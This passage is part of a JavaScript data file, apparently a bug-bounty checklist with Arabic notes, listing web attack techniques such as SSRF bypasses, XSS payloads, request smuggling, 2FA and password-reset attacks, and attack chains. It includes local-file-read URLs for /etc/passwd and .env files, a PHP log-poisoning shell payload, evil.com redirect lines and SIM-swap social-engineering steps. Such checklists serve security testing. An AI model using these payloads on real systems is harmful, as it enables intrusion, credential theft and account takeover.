{id:'iv06',name:'Date Field Manipulation',sev:'high',tags:['input-validation','logic-flaw'],desc:'تغيير التواريخ في الـ requests',detail:`<ul><li>جرب: negative dates</li><li>جرب: future dates</li><li>جرب: dates in the past</li></ul>`},
{id:'iv08',name:'Null/Empty Value Handling',sev:'high',tags:['input-validation','logic-flaw'],desc:'الـ app مش بيتعامل صح مع null values',detail:`<ul><li>جرب: <code>null</code>, <code>undefined</code>, <code>NaN</code></li><li>جرب: empty string, empty array, empty object</li></ul>`},
{id:'iv09',name:'Array/Object where String Expected',sev:'high',tags:['input-validation','type-confusion'],desc:'ابعت array بدل string',detail:`<ul><li><code>"email":["victim@x.com","attacker@x.com"]</code></li><li><code>"password":{}</code></li></ul>`},
{id:'iv10',name:'Unicode Input Handling',sev:'high',tags:['input-validation','unicode'],desc:'الـ app مش بيتعامل صح مع Unicode',detail:`<ul><li>جرب: RTL characters</li><li>جرب: zero-width characters</li><li>جرب: emoji في fields مش المفروض تقبلها</li></ul>`},
{id:'iv11',name:'Long String Input Truncation',sev:'high',tags:['input-validation','truncation'],desc:'الـ app بيـ truncate input بشكل غير آمن',detail:`<ul><li>لو username: <code>admin' --</code> + 1000 chars</li><li>الـ DB بيخزن <code>admin' --</code> = SQLi</li></ul>`},
{id:'iv12',name:'Content-Type Mismatch',sev:'high',tags:['input-validation','api'],desc:'الـ server بيقبل أي Content-Type',detail:`<ul><li>ابعت JSON بـ Content-Type: text/plain</li><li>ابعت XML بـ Content-Type: application/json</li></ul>`}
]}
,{id:'logicedge',title:'Logic Flaws — Edge Cases',icon:'🧩',color:'#1e40af',items:[
{id:'le01',name:'Account State Machine Bypass',sev:'critical',tags:['logic-flaw','state'],desc:'تجاوز الـ account state machine',detail:`<ul><li>account states: pending → active → suspended</li><li>جرب الانتقال من pending مباشرة لـ active</li></ul>`},
{id:'le02',name:'Concurrent State Modification',sev:'critical',tags:['logic-flaw','race-condition'],desc:'تعديل نفس الـ state من اتنين في نفس الوقت',detail:`<ul><li>ابعت متعارضين requests في parallel</li><li>الـ final state ممكن يكون unexpected</li></ul>`},
{id:'le04',name:'Sign-up Flow Abuse — Pre-existing Username',sev:'high',tags:['logic-flaw','registration'],desc:'استغلال sign-up flow لحجز usernames',detail:`<ul><li>سجل بـ username موجود ولكن مع email مختلف</li><li>الـ app ممكن يسمح بـ same username</li></ul>`},
{id:'le05',name:'Invite Flow — Expired Invite Reuse',sev:'high',tags:['logic-flaw','invite'],desc:'استخدام expired invite link',detail:`<ul><li>احتفظ بـ invite link</li><li>جربه بعد انتهاء صلاحيته</li></ul>`},
{id:'le06',name:'Feature Toggle Manipulation',sev:'high',tags:['logic-flaw','feature-flags'],desc:'التحكم في feature flags',detail:`<ul><li>بعض الـ apps بتسمح للـ user بتغيير feature flags</li><li><code>?feature_flag=new_checkout=true</code></li></ul>`},
{id:'le07',name:'Audit Log Tampering',sev:'high',tags:['logic-flaw','audit'],desc:'التلاعب في الـ audit logs',detail:`<ul><li>هل الـ user يقدر يعدل الـ audit logs؟</li><li>هل ممكن تعمل actions بدون تسجيل في الـ logs؟</li></ul>`},
{id:'le08',name:'Webhook Replay Attack',sev:'high',tags:['logic-flaw','webhook','replay'],desc:'إعادة إرسال webhook events',detail:`<ul><li>احتفظ بـ webhook payload</li><li>أعد إرساله مرة تانية</li><li>الـ app ممكن يعالجه مرتين</li></ul>`},
{id:'le09',name:'API Idempotency Bypass',sev:'high',tags:['logic-flaw','api'],desc:'تجاوز الـ idempotency keys',detail:`<ul><li>الـ idempotency key بيمنع duplicate requests</li><li>غير الـ key في كل request = تنفذ الـ action أكتر من مرة</li></ul>`},
{id:'le10',name:'Time-of-Check vs Time-of-Use Extended',sev:'high',tags:['logic-flaw','toctou'],desc:'TOCTOU في authorization checks',detail:`<ul><li>الـ check بيحصل في وقت والـ use في وقت تاني</li><li>بين الاتنين: غير الـ permissions/role</li></ul>`},
{id:'le11',name:'Partial Account Deletion',sev:'high',tags:['logic-flaw','account-deletion'],desc:'حذف جزئي للـ account يخلي بيانات حساسة',detail:`<ul><li>لو حذف الـ account مش بيمسح كل الـ data</li><li>الـ billing info، الـ messages، الـ files لسه موجودة</li></ul>`},
{id:'le12',name:'Two-Factor Auth Enrollment Race',sev:'high',tags:['logic-flaw','2fa','race-condition'],desc:'Race condition على 2FA enrollment',detail:`<ul><li>ابعت 2 enrollment requests في parallel</li><li>ممكن ينتج: 2FA disabled أو wrong device</li></ul>`}
]}
,{id:'session2',title:'Session Attacks — Advanced',icon:'🍪',color:'#7f1d1d',items:[
{id:'ses2_01',name:'Session Upgrade Attack',sev:'critical',tags:['session','privilege-escalation'],desc:'ترقية صلاحيات الـ session بعد الـ authentication',detail:`<ul><li>بعض الـ apps بتعمل session upgrade عند الـ login</li><li>جرب تتحكم في الـ upgrade parameters</li></ul>`},
{id:'ses2_02',name:'Session Confusion — Multiple Sessions Same Token',sev:'high',tags:['session','confusion'],desc:'نفس الـ session token بيشتغل على accounts مختلفة',detail:`<ul><li>سجل من حسابين في parallel</li><li>هل الـ tokens متشابهة أو متداخلة؟</li></ul>`},
{id:'ses2_03',name:'Session Puzzle — Partial Auth State',sev:'critical',tags:['session','auth','logic-flaw'],desc:'استغلال partial authentication state',detail:`<ul><li>سجل دخول بدون إكمال كل الـ steps</li><li>هل ممكن تنفذ actions بـ incomplete session؟</li></ul>`},
{id:'ses2_04',name:'JWT — Claim Injection via Header',sev:'critical',tags:['session','jwt','injection'],desc:'حقن claims في الـ JWT header',detail:`<ul><li>بعض الـ libraries بتقرأ claims من الـ header</li><li><code>{"alg":"HS256","kid":"x","admin":true}</code></li></ul>`},
{id:'ses2_05',name:'Cookie — Path Attribute Bypass',sev:'medium',tags:['session','cookie','path'],desc:'تجاوز الـ Path attribute في cookies',detail:`<ul><li>Cookie: session=x; Path=/api</li><li>هل الـ cookie بتتبعت على paths تانية؟</li></ul>`},
{id:'ses2_06',name:'Session Riding via CSRF',sev:'high',tags:['session','csrf'],desc:'استغلال الـ session في CSRF attack',detail:`<ul><li>الـ session cookie automatically attached مع requests</li><li>CSRF attack بيستغل ده</li></ul>`},
{id:'ses2_07',name:'Forced Session Expiry Bypass',sev:'medium',tags:['session','bypass'],desc:'تجاوز session expiry enforcement',detail:`<ul><li>بعض الـ apps بتـ expire sessions server-side</li><li>جرب استخدام expired session ID في requests</li></ul>`}]}
,{id:'ssrf2',title:'SSRF — Advanced Bypasses',icon:'🔗',color:'#164e63',items:[
{id:'ssrf2_01',name:'SSRF Bypass — DNS Rebinding',sev:'critical',tags:['ssrf','dns-rebinding','bypass'],desc:'DNS rebinding لتجاوز SSRF IP filters',detail:`<ul><li>DNS record: أول resolve = external IP (pass filter)</li><li>ثاني resolve = internal IP</li><li>الـ server يفتح الـ connection على internal IP</li></ul>`},
{id:'ssrf2_02',name:'SSRF Bypass — IPv6',sev:'high',tags:['ssrf','ipv6','bypass'],desc:'استخدام IPv6 لتجاوز الـ SSRF filter',detail:`<ul><li>جرب: <code>http://[::1]/</code></li><li>جرب: <code>http://[::ffff:127.0.0.1]/</code></li><li>جرب: <code>http://[0:0:0:0:0:ffff:7f00:0001]/</code></li></ul>`},
{id:'ssrf2_03',name:'SSRF Bypass — Decimal/Hex IP',sev:'high',tags:['ssrf','bypass'],desc:'استخدام alternative IP formats',detail:`<ul><li>Decimal: <code>http://2130706433/</code> = 127.0.0.1</li><li>Hex: <code>http://0x7f000001/</code></li><li>Octal: <code>http://0177.0000.0000.0001/</code></li></ul>`},
{id:'ssrf2_04',name:'SSRF Bypass — URL Confusion',sev:'high',tags:['ssrf','bypass'],desc:'استخدام URL confusion techniques',detail:`<ul><li><code>http://127.1/</code></li><li><code>http://0/</code></li><li><code>http://127.000.000.1/</code></li></ul>`},
{id:'ssrf2_05',name:'SSRF via Cloud Metadata — Kubernetes',sev:'critical',tags:['ssrf','kubernetes'],desc:'SSRF للوصول لـ Kubernetes API',detail:`<ul><li><code>http://kubernetes.default.svc/api/v1/secrets</code></li><li><code>http://10.0.0.1:443/api/v1/secrets</code></li></ul>`},
{id:'ssrf2_06',name:'SSRF — Protocol Smuggling via Gopher',sev:'critical',tags:['ssrf','gopher','rce'],desc:'SSRF مع gopher:// للـ protocol smuggling',detail:`<ul><li><code>gopher://localhost:25/...</code> (SMTP)</li><li><code>gopher://localhost:6379/...</code> (Redis)</li><li>استخدم Gopherus tool</li></ul>`},
{id:'ssrf2_07',name:'SSRF — File Protocol for Local File Read',sev:'critical',tags:['ssrf','lfi'],desc:'SSRF بـ file:// protocol لقراءة local files',detail:`<ul><li><code>file:///etc/passwd</code></li><li><code>file:///proc/self/environ</code></li><li><code>file:///var/www/html/.env</code></li></ul>`},
{id:'ssrf2_08',name:'SSRF — Time-based Detection',sev:'medium',tags:['ssrf','blind','timing'],desc:'كشف blind SSRF بـ timing',detail:`<ul><li><code>http://169.254.169.254/</code> بياخد وقت أطول من العادي</li><li>الفرق في الـ response time = confirmation</li></ul>`},
{id:'ssrf2_09',name:'SSRF — via Import/Export Features',sev:'critical',tags:['ssrf','import'],desc:'SSRF في import/export features',detail:`<ul><li>Import من URL: <code>http://internal-service/api/data</code></li><li>Export to URL: webhook على internal service</li></ul>`},
{id:'ssrf2_10',name:'SSRF — Header Injection for Internal Routing',sev:'high',tags:['ssrf','headers'],desc:'حقن headers للـ internal routing',detail:`<ul><li><code>X-Forwarded-For: 169.254.169.254</code></li><li>بعض الـ internal services بتثق في هذه الـ headers</li></ul>`}
]}
,{id:'xss2',title:'XSS — Advanced Payloads & Bypass',icon:'💻',color:'#6b21a8',items:[
{id:'xss2_01',name:'XSS — CSP Bypass via Base Tag',sev:'high',tags:['xss','csp','bypass'],desc:'تجاوز CSP بـ base tag injection',detail:`<ul><li><code>&lt;base href='https://evil.com/'&gt;</code></li><li>الـ relative URLs بتروح لـ evil.com</li></ul>`},
{id:'xss2_02',name:'XSS — CSP Bypass via Angular',sev:'high',tags:['xss','csp','angular'],desc:'تجاوز CSP في Angular apps',detail:`<ul><li><code>{{constructor.constructor('alert(1)')()}}</code></li><li>Angular template injection</li></ul>`},
{id:'xss2_03',name:'XSS — Event Handler Injection',sev:'high',tags:['xss','event-handler'],desc:'حقن event handlers',detail:`<ul><li><code>&lt;img src=x onerror=alert(1)&gt;</code></li><li><code>&lt;input onfocus=alert(1) autofocus&gt;</code></li><li><code>&lt;video onplay=alert(1) autoplay&gt;</code></li></ul>`},
{id:'xss2_04',name:'XSS — CSS Injection via style Attribute',sev:'medium',tags:['xss','css'],desc:'حقن CSS في style attribute',detail:`<ul><li><code>style="background:url('javascript:alert(1)')"</code></li><li><code>style="-moz-binding:url('data:text/xml...')"</code></li></ul>`},
{id:'xss2_05',name:'XSS — via innerHTML Assignment',sev:'high',tags:['xss','dom'],desc:'XSS عبر innerHTML',detail:`<ul><li><code>element.innerHTML = userInput</code></li><li><code>&lt;img src=x onerror=alert(1)&gt;</code></li></ul>`},
{id:'xss2_06',name:'XSS — Reflected in JSON Response',sev:'high',tags:['xss','json'],desc:'XSS في JSON response rendered as HTML',detail:`<ul><li><code>{"name":"&lt;script&gt;alert(1)&lt;/script&gt;"}</code></li><li>لو الـ JSON بيتعرض بدون encoding</li></ul>`},
{id:'xss2_07',name:'XSS — via document.write',sev:'high',tags:['xss','dom'],desc:'XSS عبر document.write',detail:`<ul><li><code>document.write(userInput)</code></li><li><code>&lt;script&gt;document.write('&lt;img src=x onerror=alert(1)&gt;')&lt;/script&gt;</code></li></ul>`},
{id:'xss2_08',name:'XSS — via location.hash',sev:'high',tags:['xss','dom'],desc:'XSS عبر location.hash',detail:`<ul><li><code>eval(location.hash.slice(1))</code></li><li>URL: <code>https://target.com/page#alert(1)</code></li></ul>`},
{id:'xss2_09',name:'XSS — Template Literal Injection',sev:'high',tags:['xss','template-literal'],desc:'حقن في JavaScript template literals',detail:`<ul><li><code>var x = 'Hello &#36;{userInput}'</code></li><li><code>userInput = \'&#36;{alert(1)}\'</code></li></ul>`},
{id:'xss2_10',name:'XSS — via Attribute Injection',sev:'high',tags:['xss','attribute'],desc:'حقن XSS في HTML attributes',detail:`<ul><li><code>&lt;a href="userInput"&gt;</code></li><li><code>userInput = javascript:alert(1)</code></li></ul>`},
{id:'xss2_11',name:'XSS — Bypass via HTML Encoding',sev:'high',tags:['xss','bypass','encoding'],desc:'تجاوز filter بـ HTML encoding',detail:`<ul><li><code>&amp;#60;script&amp;#62;alert(1)&amp;#60;/script&amp;#62;</code></li><li><code>&amp;#x3c;script&amp;#x3e;alert(1)&amp;#x3c;/script&amp;#x3e;</code></li></ul>`},
{id:'xss2_12',name:'XSS — Bypass Sanitizer via Recursive Nesting',sev:'high',tags:['xss','bypass','sanitizer'],desc:'تجاوز الـ sanitizer بـ recursive nesting',detail:`<ul><li><code>&lt;scr&lt;script&gt;ipt&gt;alert(1)&lt;/scr&lt;/script&gt;ipt&gt;</code></li></ul>`}
]}
,{id:'pwdsec',title:'Password Security Vulnerabilities',icon:'🔏',color:'#7c2d12',items:[
{id:'pw01',name:'Password — Stored in Plaintext',sev:'critical',tags:['password','plaintext'],desc:'الـ passwords مخزنة بدون hashing',detail:`<ul><li>لو ظهر الـ password في email welcome = plaintext</li><li>لو reset password بيعيدلك نفس الـ password = plaintext</li></ul>`},
{id:'pw02',name:'Password — Weak Hashing (MD5/SHA1)',sev:'high',tags:['password','hashing'],desc:'استخدام weak hashing algorithms',detail:`<ul><li>MD5/SHA1 = سريع جداً = brute forceable</li><li>ابحث عن hash format في الـ password reset emails</li></ul>`},
{id:'pw04',name:'Password — Change Without Current Password',sev:'high',tags:['password','ato'],desc:'تغيير الباسورد بدون الباسورد الحالي',detail:`<ul><li>في settings: هل بيطلب الباسورد الحالي؟</li><li>لو لأ + مفيش CSRF protection = ATO via CSRF/Clickjacking</li></ul>`},
{id:'pw07',name:'Password — Transmitted in URL',sev:'high',tags:['password','url'],desc:'الباسورد بيتبعت في URL',detail:`<ul><li><code>GET /login?password=secret</code></li><li>الباسورد في URL = logs exposure</li></ul>`},
{id:'pw08',name:'Password — Exposed in API Response',sev:'critical',tags:['password','api'],desc:'الـ password بيظهر في الـ API response',detail:`<ul><li>شوف الـ GET /profile response</li><li>دور على: password, password_hash, old_password</li></ul>`}
]}
,{id:'chains2',title:'Advanced Attack Chains',icon:'🔗',color:'#78350f',items:[
{id:'ch2_01',name:'Chain: SSRF → Internal SMTP → Phishing',sev:'critical',tags:['chain','ssrf','smtp','phishing'],desc:'SSRF على internal SMTP server',detail:`<ul><li>SSRF → <code>gopher://localhost:25/</code></li><li>إرسال phishing email من internal mail server</li><li>الـ victim يثق في الـ email</li></ul>`},
{id:'ch2_02',name:'Chain: LFI → Log Poisoning → RCE',sev:'critical',tags:['chain','lfi','rce'],desc:'LFI + log poisoning = RCE',detail:`<ul><li>اكتب PHP code في User-Agent: <code>&lt;?php system($_GET['cmd']); ?&gt;</code></li><li>اقرأ الـ access log بـ LFI: <code>?file=../../logs/access.log</code></li><li><code>?file=../../logs/access.log&cmd=id</code></li></ul>`},
{id:'ch2_03',name:'Chain: Open Redirect → CSRF Bypass → Account Takeover',sev:'critical',tags:['chain','open-redirect','csrf','ato'],desc:'Open redirect لتجاوز Referer-based CSRF protection',detail:`<ul><li>Referer-based CSRF check: يقبل لو Referer من target.com</li><li>Open redirect على target.com → evil.com</li><li>الـ Referer = target.com/redirect → CSRF bypass</li></ul>`},
{id:'ch2_04',name:'Chain: Weak Password Reset + No Rate Limit → Account Takeover',sev:'critical',tags:['chain','password-reset','brute-force','ato'],desc:'Brute force على short reset token',detail:`<ul><li>Token قصير (6 digits) + no rate limit</li><li>1,000,000 احتمالات = brute forceable</li></ul>`},
{id:'ch2_05',name:'Chain: GraphQL IDOR + Mass Assignment → Admin',sev:'critical',tags:['chain','graphql','idor','mass-assignment'],desc:'GraphQL IDOR + mass assignment = admin',detail:`<ul><li>IDOR على GraphQL node → access user data</li><li>Mass assignment في mutation → role:admin</li></ul>`},
{id:'ch2_06',name:'Chain: HTTP Smuggling → Session Hijack → ATO',sev:'critical',tags:['chain','smuggling','session','ato'],desc:'Request smuggling لسرقة sessions',detail:`<ul><li>Smuggle request يظهر في response لـ user تاني</li><li>الـ response بيحتوي على session token</li></ul>`},
{id:'ch2_07',name:'Chain: Prototype Pollution → XSS → Cookie Theft',sev:'critical',tags:['chain','prototype-pollution','xss','ato'],desc:'Prototype pollution → XSS',detail:`<ul><li>Prototype pollution بيضيف property للـ Object.prototype</li><li>الـ property بتتـ render في HTML = XSS</li></ul>`},
{id:'ch2_08',name:'Chain: CORS + XSS → Complete Account Takeover',sev:'critical',tags:['chain','cors','xss','ato'],desc:'CORS misconfiguration + XSS = full ATO',detail:`<ul><li>XSS بيستغل الـ CORS misconfiguration</li><li>يقرأ CSRF token + API responses + يعمل ATO</li></ul>`},
{id:'ch2_09',name:'Chain: SQLi → Password Hash → Password Spray',sev:'critical',tags:['chain','sqli','password'],desc:'SQLi → extract hashes → crack → spray',detail:`<ul><li>SQLi → user table</li><li>استخراج hashes → crack بـ hashcat</li><li>Password spray على المستخدمين</li></ul>`},
{id:'ch2_10',name:'Chain: IDOR + Race Condition → Financial Fraud',sev:'critical',tags:['chain','idor','race-condition','financial'],desc:'IDOR + race condition = financial fraud',detail:`<ul><li>IDOR على payment endpoint</li><li>Race condition على الـ charge</li></ul>`},
{id:'ch2_11',name:'Chain: Subdomain Enum + Takeover + XSS + ATO',sev:'critical',tags:['chain','subdomain','takeover','xss','ato'],desc:'سلسلة كاملة من recon لـ ATO',detail:`<ul><li>Enumerate subdomains → جد dangling CNAME → Takeover → Host XSS → ATO</li></ul>`},
{id:'ch2_12',name:'Chain: Template Injection + SSRF + RCE',sev:'critical',tags:['chain','ssti','ssrf','rce'],desc:'SSTI → SSRF → RCE',detail:`<ul><li>SSTI في template engine</li><li>استخدم الـ RCE للـ SSRF على internal services</li><li>Access internal APIs → more impact</li></ul>`},
{id:'ch2_13',name:'Chain: Blind XSS + Admin Panel + Data Exfil',sev:'critical',tags:['chain','xss','blind','data-exfil'],desc:'Blind XSS في admin panel لسرقة data',detail:`<ul><li>XSS payload في support ticket</li><li>Admin يفتح الـ ticket → XSS بيتنفذ</li><li>استخراج: admin session, user data, API keys</li></ul>`},
{id:'ch2_14',name:'Chain: Email Spoofing + Magic Link + ATO',sev:'critical',tags:['chain','email','spoofing','ato'],desc:'Email spoofing لاستقبال magic login links',detail:`<ul><li>SPF misconfiguration → email spoofing</li><li>طلب magic link للـ victim email</li><li>استقبال الـ magic link → login</li></ul>`},
{id:'ch2_15',name:'Chain: NoSQL + Auth Bypass + Mass User Data Extraction',sev:'critical',tags:['chain','nosql','data-exfil','ato'],desc:'NoSQL injection → admin → data exfil',detail:`<ul><li>NoSQL injection → bypass login</li><li>Admin access → extract all users data</li></ul>`}
]}
,{id:'bac2',title:'Broken Access Control — Patterns',icon:'🚪',color:'#713f12',items:[
{id:'bac2_01',name:'BAC — Unprotected API Endpoints',sev:'critical',tags:['bac','api'],desc:'API endpoints بدون authentication',detail:`<ul><li>دور على endpoints في JS files مش في الـ UI</li><li>ابعت requests بدون Authorization header</li></ul>`},
{id:'bac2_02',name:'BAC — Predictable Resource Locations',sev:'high',tags:['bac','idor'],desc:'Resource locations متوقعة',detail:`<ul><li><code>/files/user_1/document.pdf</code></li><li><code>/reports/2024/january/report.xlsx</code></li></ul>`},
{id:'bac2_03',name:'BAC — Hidden Admin Interface',sev:'critical',tags:['bac','admin'],desc:'Admin interface مخفية بس accessible',detail:`<ul><li><code>/admin</code>, <code>/manage</code>, <code>/control</code></li><li><code>/backend</code>, <code>/cms</code>, <code>/dashboard</code></li></ul>`},
{id:'bac2_04',name:'BAC — Insecure Direct File Access',sev:'high',tags:['bac','file-access'],desc:'ملفات accessible مباشرة بدون authorization',detail:`<ul><li><code>/uploads/private/user_123.pdf</code></li><li><code>/documents/confidential/report.xlsx</code></li></ul>`},
{id:'bac2_05',name:'BAC — Account Status Ignored',sev:'critical',tags:['bac','auth'],desc:'الـ app بيتجاهل account status',detail:`<ul><li>suspended account لسه يقدر يـ authenticate</li><li>الـ token بتاع الـ suspended account لسه شغال</li></ul>`},
{id:'bac2_06',name:'BAC — Privilege Escalation via URL Parameter',sev:'critical',tags:['bac','privesc'],desc:'رفع الصلاحيات بـ URL parameter',detail:`<ul><li><code>?admin=1</code></li><li><code>?role=administrator</code></li></ul>`},
{id:'bac2_07',name:'BAC — Missing Authorization on State-Changing Actions',sev:'critical',tags:['bac','csrf'],desc:'State-changing actions بدون authorization',detail:`<ul><li>DELETE/PUT/PATCH endpoints بدون proper auth check</li></ul>`},
{id:'bac2_08',name:'BAC — Cross-Origin Resource Sharing Misconfiguration',sev:'critical',tags:['bac','cors'],desc:'CORS misconfiguration تسمح بـ cross-origin access',detail:`<ul><li>Allow-Origin: * مع Allow-Credentials: true</li></ul>`},
{id:'bac2_09',name:'BAC — Debug Endpoint Exposed in Production',sev:'critical',tags:['bac','debug'],desc:'Debug endpoints في production',detail:`<ul><li><code>/debug</code>, <code>/test</code>, <code>/_debug</code></li><li><code>/api/debug</code>, <code>/api/test</code></li></ul>`},
{id:'bac2_10',name:'BAC — Authorization Based on Request Parameter Only',sev:'critical',tags:['bac','idor'],desc:'Authorization بتعتمد على parameter بس',detail:`<ul><li><code>GET /data?user_id=123</code></li><li>الـ server بيرجع data لـ user_id بدون التحقق من الـ session</li></ul>`}
]}
,{id:'pwdreset2',title:'Password Reset — Edge Cases',icon:'🔄',color:'#881337',items:[
{id:'pr2_01',name:'Reset Token — HMAC Predictable',sev:'critical',tags:['password-reset','token','hmac'],desc:'الـ reset token = HMAC(email + timestamp)',detail:`<ul><li>لو عارف الـ secret key: توقع أي token</li><li>جرب تخمين الـ secret: password, secret, key</li></ul>`},
{id:'pr2_02',name:'Reset via Expired Session',sev:'high',tags:['password-reset','session'],desc:'Reset باستخدام expired session',detail:`<ul><li>طلب reset وانت logged in</li><li>بعد انتهاء الـ session: هل الـ reset link لسه شغال؟</li></ul>`},
{id:'pr2_03',name:'Reset — Bruteforce via Timing Attack',sev:'high',tags:['password-reset','timing','brute-force'],desc:'Timing attack على token validation',detail:`<ul><li>Valid token = longer validation time</li><li>Invalid token = faster rejection</li><li>استخدم لـ brute force</li></ul>`},
{id:'pr2_04',name:'Reset — Token in POST Body Reflected',sev:'high',tags:['password-reset','token','info-disclosure'],desc:'الـ token بيتعكس في الـ response',detail:`<ul><li>بعض الـ reset endpoints بترجع الـ token في الـ response</li><li>حتى لو الـ token اتبعت في email</li></ul>`},
{id:'pr2_05',name:'Reset — No Account Lockout After Wrong Token',sev:'high',tags:['password-reset','brute-force'],desc:'مفيش lockout على غلط token',detail:`<ul><li>جرب 1000 token مختلف</li><li>هل في rate limit؟</li></ul>`},
{id:'pr2_06',name:'Reset — Same Token for Multiple Accounts',sev:'critical',tags:['password-reset','token','logic-flaw'],desc:'نفس الـ token بيشتغل على أكتر من account',detail:`<ul><li>اطلب reset لـ account A → امسك الـ token</li><li>جرب نفس الـ token على account B</li></ul>`},
{id:'pr2_07',name:'Reset — Token Reuse After Password Change',sev:'high',tags:['password-reset','token'],desc:'الـ token لسه شغال بعد تغيير الباسورد',detail:`<ul><li>غير الباسورد</li><li>جرب نفس الـ token تاني</li></ul>`},
{id:'pr2_08',name:'Reset — Account Takeover via Email Append',sev:'high',tags:['password-reset','email','injection'],desc:'إضافة email الأتاكر في الـ reset request',detail:`<ul><li><code>{"email":"victim@x.com victim2@x.com"}</code></li><li><code>{"email":"victim@x.com
extra:attacker@x.com"}</code></li></ul>`}
]}
,{id:'twofa2',title:'2FA — More Attack Vectors',icon:'🔢',color:'#9d174d',items:[
{id:'fa2_01',name:'2FA — SIM Swap via Social Engineering',sev:'high',tags:['2fa','sim-swap'],desc:'SIM swap لاستقبال SMS OTP',detail:`<ul><li>اتصل بـ carrier وادعي إنك محتاج SIM جديد</li><li>لو ناجح = كل SMS OTPs بتيجيلك</li></ul>`},
{id:'fa2_02',name:'2FA — SS7 Attack on SMS',sev:'high',tags:['2fa','ss7'],desc:'SS7 vulnerability لاعتراض SMS',detail:`<ul><li>SS7 protocol vulnerabilities تسمح باعتراض SMS</li><li>استخدم SS7 tools للاعتراض</li></ul>`},
{id:'fa2_03',name:'2FA — Brute Force on OTP Window',sev:'high',tags:['2fa','brute-force'],desc:'Brute force على الـ OTP في وقت قصير',detail:`<ul><li>6-digit OTP = 1,000,000 احتمالات</li><li>لو الـ window واسع + no rate limit = vulnerable</li></ul>`},
{id:'fa2_04',name:'2FA — Bypass via Account Recovery Flow',sev:'critical',tags:['2fa','account-recovery','bypass'],desc:'تجاوز 2FA عبر account recovery',detail:`<ul><li>بعض الـ recovery flows بتتجاوز الـ 2FA</li><li>جرب: forgot password بدل الـ 2FA</li></ul>`},
{id:'fa2_05',name:'2FA — TOTP Secret Leakage',sev:'critical',tags:['2fa','totp','secret'],desc:'تسريب TOTP secret',detail:`<ul><li>الـ QR code بيحتوي على الـ TOTP secret</li><li>دور على الـ TOTP secret في API responses</li></ul>`},
{id:'fa2_06',name:'2FA — Weak Recovery Codes',sev:'high',tags:['2fa','recovery-codes'],desc:'Recovery codes ضعيفة',detail:`<ul><li>كم طول الـ recovery code؟</li><li>هل في rate limit على recovery code attempts?</li></ul>`},
{id:'fa2_07',name:'2FA — Bypass via Trusted Device Manipulation',sev:'high',tags:['2fa','trusted-device','bypass'],desc:'تغيير الـ trusted device flag',detail:`<ul><li>بعض الـ apps بتخزن trusted devices في cookie</li><li>غير الـ cookie لتجاوز الـ 2FA</li></ul>`}
]}
,{id:'smuggling',title:'HTTP Request Smuggling — Advanced',icon:'📦',color:'#1e3a8a',items:[
{id:'smug01',name:'CL.TE Basic Smuggling',sev:'critical',tags:['smuggling','http'],desc:'Frontend بيستخدم Content-Length، Backend TE',detail:`<ul><li>Payload: CL بيقول body أقصر من الحقيقي</li><li>Backend بيشوف الـ extra bytes كـ بداية request جديد</li></ul>`},
{id:'smug02',name:'TE.CL Basic Smuggling',sev:'critical',tags:['smuggling','http'],desc:'Frontend TE، Backend CL',detail:`<ul><li>نفس الفكرة بالعكس</li><li>استخدم HTTP Request Smuggler في Burp</li></ul>`},
{id:'smug03',name:'TE.TE Obfuscation',sev:'critical',tags:['smuggling','http'],desc:'كلاهما بيستخدم TE بس بـ different interpretation',detail:`<ul><li><code>Transfer-Encoding: chunked\r\nTransfer-Encoding: x</code></li><li>الـ frontend بيستخدم الأول، الـ backend يتحير</li></ul>`},
{id:'smug04',name:'HTTP/2 to HTTP/1 Downgrade',sev:'critical',tags:['smuggling','http2'],desc:'HTTP/2 request بيتحول لـ HTTP/1.1 بشكل غلط',detail:`<ul><li>حقن \r\n في HTTP/2 headers</li><li>بيتحول لـ header injection في HTTP/1.1</li></ul>`},
{id:'smug05',name:'Request Smuggling → Cache Poisoning',sev:'critical',tags:['smuggling','cache'],desc:'استخدام smuggling لتسميم الـ cache',detail:`<ul><li>Smuggle request بـ XSS payload</li><li>الـ cache بيخزن الـ response</li></ul>`},
{id:'smug06',name:'Request Smuggling → SSRF',sev:'critical',tags:['smuggling','ssrf'],desc:'استخدام smuggling للوصول لـ internal endpoints',detail:`<ul><li>Smuggle request لـ internal endpoint</li><li>بيمر بالـ WAF لأنه داخل HTTP request عادي</li></ul>`},
{id:'smug07',name:'Request Smuggling → Credential Hijacking',sev:'critical',tags:['smuggling','ato','session'],desc:'اعتراض credentials بـ request smuggling',detail:`<ul><li>Smuggle partial request prefix</li><li>الـ backend بيضيف request تاني = prefix + victim request</li></ul>`},
{id:'smug08',name:'Browser-Powered Desync',sev:'high',tags:['smuggling','browser'],desc:'Request smuggling عبر browser فقط',detail:`<ul><li>بعض الـ desync attacks ممكن تتنفذ من browser</li><li>يشتغل مع HTTPS connections</li></ul>`}
]}
,{id:'dom',title:'DOM-based Attacks',icon:'🌐',color:'#065f46',items:[
{id:'dom01',name:'DOM XSS via location.search',sev:'high',tags:['dom','xss'],desc:'DOM XSS عبر URL query parameters',detail:`<ul><li><code>document.getElementById('x').innerHTML = location.search.split('?q=')[1]</code></li><li>URL: <code>?q=&lt;img src=x onerror=alert(1)&gt;</code></li></ul>`},
{id:'dom02',name:'DOM XSS via document.referrer',sev:'high',tags:['dom','xss'],desc:'DOM XSS عبر document.referrer',detail:`<ul><li><code>document.write(document.referrer)</code></li><li>ابعت request من page بـ malicious URL</li></ul>`},
{id:'dom03',name:'DOM Clobbering',sev:'high',tags:['dom','prototype-pollution'],desc:'تغيير DOM properties بـ HTML injection',detail:`<ul><li><code>&lt;a id=x name=y href=javascript:alert(1)&gt;</code></li><li>بيؤثر على الـ JS code اللي بيستخدم DOM elements</li></ul>`},
{id:'dom04',name:'DOM XSS via postMessage',sev:'high',tags:['dom','xss','postmessage'],desc:'DOM XSS عبر postMessage',detail:`<ul><li><code>window.addEventListener('message', e => eval(e.data))</code></li><li>ابعت: <code>alert(1)</code></li></ul>`},
{id:'dom05',name:'Client-Side Template Injection',sev:'high',tags:['dom','ssti','angular'],desc:'Template injection في client-side templates',detail:`<ul><li>Angular: <code>{{constructor.constructor('alert(1)')()}}</code></li><li>Vue: <code>{{_c.constructor('alert(1)')()}}</code></li></ul>`},
{id:'dom06',name:'DOM-based Open Redirect',sev:'medium',tags:['dom','open-redirect'],desc:'Open redirect بيحصل client-side',detail:`<ul><li><code>location.href = location.hash.slice(1)</code></li><li>URL: <code>#https://evil.com</code></li></ul>`},
